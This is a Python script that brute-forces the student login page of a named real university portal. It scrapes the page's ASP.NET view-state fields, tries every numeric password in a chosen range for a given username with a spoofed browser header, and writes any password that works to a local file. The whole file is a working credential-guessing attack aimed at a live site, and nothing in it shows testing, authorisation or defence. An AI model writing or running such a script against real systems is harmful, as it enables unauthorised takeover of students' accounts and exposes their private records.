import requests
from bs4 import BeautifulSoup
headers = {
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Connection": "keep-alive",
    "Upgrade-Insecure-Requests": "1",
    "Cache-Control": "no-cache",
    "Pragma": "no-cache",
}

def brute(username,start,end):
    url = "https://sms.iul.ac.in/Student/login.aspx"
    session = requests.Session()
    responce = session.get(url)
    soup = BeautifulSoup(responce.text, "html.parser")
    viewstate = soup.find("input", {"id": "__VIEWSTATE"})["value"]
    viewstategen = soup.find("input", {"id": "__VIEWSTATEGENERATOR"})["value"]
    eventval = soup.find("input", {"id": "__EVENTVALIDATION"})["value"]
    for password in range(start,end):
        password = str(password)
        data = {
            "__VIEWSTATE": viewstate,
            "__VIEWSTATEGENERATOR": viewstategen,
            "__EVENTVALIDATION": eventval,
            "txtun": username,
            "txtpass": password,
            "btnlog": "LOGIN"
        }
        login_reponce = session.post(url, data=data,headers=headers)
        print("trying",password)
        if "scrollSpeed" in login_reponce.text:
            print(password)
            with open("pass.txt","a") as f:
                f.write(f"{username}:{password}\n")

            return password
if __name__ == "__main__":

    username = input("Enter username: ")
    start = int(input("Enter starting number of range: "))
    end = int(input("Enter ending number of range: "))
    brute(username,start,end)

    